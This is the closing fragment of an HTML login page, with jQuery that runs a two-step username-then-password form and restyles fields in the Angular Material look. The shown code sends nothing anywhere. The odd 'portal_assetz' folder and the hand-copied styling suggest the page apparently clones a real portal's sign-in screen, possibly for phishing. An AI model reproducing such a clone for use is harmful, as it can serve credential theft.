                    </div>
                </tngx-footer-nav-desktop>
            </div>
        </tngx-main-page>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#form1").submit(function (e) {
                    e.preventDefault();
                    $("#username").val($("#xusername").val());
                    $("#yusername").text($("#xusername").val());
                    $("#step1").hide();
                    $("#step2").show();
                    $("#footerInfo").show();
                    $("#footerInfo2").hide();
                });
                $("#back").click(function () {
                    $("#step1").show();
                    $("#step2").hide();
                    $("#footerInfo").hide();
                    $("#footerInfo2").show();
                });
                var allInputs = $(":input:not(button)");
                allInputs.focusin(function () {
                    $(this).parent().parent().parent().parent().addClass("mat-focused");
                    $(this).parent().parent().parent().parent().addClass("mat-form-field-should-float");
                });
                allInputs.focusout(function () {
                    $(this).parent().parent().parent().parent().removeClass("mat-focused");
                    $(this).parent().parent().parent().parent().removeClass("mat-form-field-should-float");
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().parent().parent().addClass("mat-form-field-invalid");
                                $(this).parent().parent().next().hide();
                                $(this).parent().parent().next().next().show();
                            } else {
                                $(this).parent().parent().parent().parent().removeClass("mat-form-field-invalid");
                                $(this).parent().parent().next().show();
                                $(this).parent().parent().next().next().hide();
                                $(this).parent().parent().parent().parent().addClass("mat-form-field-should-float");
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>